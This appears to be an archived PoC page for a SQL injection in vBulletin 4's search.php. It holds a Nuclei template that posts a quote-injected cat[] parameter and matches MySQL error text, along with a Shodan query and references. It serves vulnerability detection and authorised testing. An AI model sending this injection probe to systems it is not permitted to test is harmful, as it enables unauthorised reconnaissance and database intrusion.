---
title: 'vbulletin-search-sqli: vBulletin `Search.php` - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: vbulletin
product: vBulletin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/vbulletin-search-sqli.yaml
biupoc_url: https://poc.biu.life/ti/tvCveFngho9eOA55CBlPvACeLsv5oDVn51hyC6ODT0yBGgHWIVK7qUOV2xSylRNwpw-ZoVDIS6u63TRvuWZrsFJLRclZHSzRXA1inQ
references:
- https://www.exploit-db.com/exploits/17314
- https://www.invicti.com/web-application-vulnerabilities/vbulletin-4-up-to-4-1-2-search-php-sql-injection
- https://www.acunetix.com/vulnerabilities/web/vbulletin-4-up-to-4-1-2-search-php-sql-injection/
- https://ganmax.com/vbulletin-4-0-x-4-1-2-search-php-cat-param-sql-injection-exploit/
- https://blog.sucuri.net/2011/05/vbulleting-sql-injection-vulnerability-update-now.html
- https://www.exploit-db.com/exploits/38489
- https://nvd.nist.gov/vuln/detail/CVE-2016-6195
- https://pentest-tools.com/vulnerabilities-exploits/vbulletin-423-sql-injection_3420
---

# vbulletin-search-sqli: vBulletin `Search.php` - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tvCveFngho9eOA55CBlPvACeLsv5oDVn51hyC6ODT0yBGgHWIVK7qUOV2xSylRNwpw-ZoVDIS6u63TRvuWZrsFJLRclZHSzRXA1inQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：vBulletin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

vBulletin 4 is vulnerable to an SQL injection vulnerability, which may allow an attacker can execute malicious SQL statements that control a web application's database server.

## PoC

```yaml
id: vbulletin-search-sqli

info:
  name: vBulletin `Search.php` - SQL Injection
  author: MaStErChO
  severity: high
  description: |
    vBulletin 4 is vulnerable to an SQL injection vulnerability, which may allow an attacker can execute malicious SQL statements that control a web application's database server.
  remediation: Upgrade to the latest version of vBulletin.
  reference:
    - https://www.exploit-db.com/exploits/17314
    - https://web.archive.org/web/20181129123620/https://j0hnx3r.org/vbulletin-4-x-sql-injection-vulnerability/
  classification:
    cpe: cpe:2.3:a:vbulletin:vbulletin:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    vendor: vbulletin
    product: vbulletin
    shodan-query: http.component:"vBulletin"
  tags: vbulletin,sqli,vuln

http:
  - raw:
      - |
        POST /search.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        contenttypeid=7&do=process&humanverify=1&cat[]=-1%27

    host-redirects: true
    max-redirects: 3
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "type=dberror"
          - "MySQL Error"
        condition: and

      - type: status
        status:
          - 200
          - 503
        condition: or
# digest: 490a0046304402204f50af649a0e4edb71ff575a7699d87270a7f9c74646cbafd06a6db91935a67602201f845e8c7f51f962d37d67397ea8d402f052a68113442b0dde24e84dd627fd54:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vbulletin-search-sqli-vbulletin-search-php-sql-injection.yaml`](../../pocs/2025/2025_vbulletin-search-sqli-vbulletin-search-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vbulletin/vbulletin-search-sqli.yaml
- https://www.exploit-db.com/exploits/17314
- https://www.invicti.com/web-application-vulnerabilities/vbulletin-4-up-to-4-1-2-search-php-sql-injection
- https://www.acunetix.com/vulnerabilities/web/vbulletin-4-up-to-4-1-2-search-php-sql-injection/
- https://ganmax.com/vbulletin-4-0-x-4-1-2-search-php-cat-param-sql-injection-exploit/
- https://blog.sucuri.net/2011/05/vbulleting-sql-injection-vulnerability-update-now.html
- https://www.exploit-db.com/exploits/38489
- https://nvd.nist.gov/vuln/detail/CVE-2016-6195
- https://pentest-tools.com/vulnerabilities-exploits/vbulletin-423-sql-injection_3420
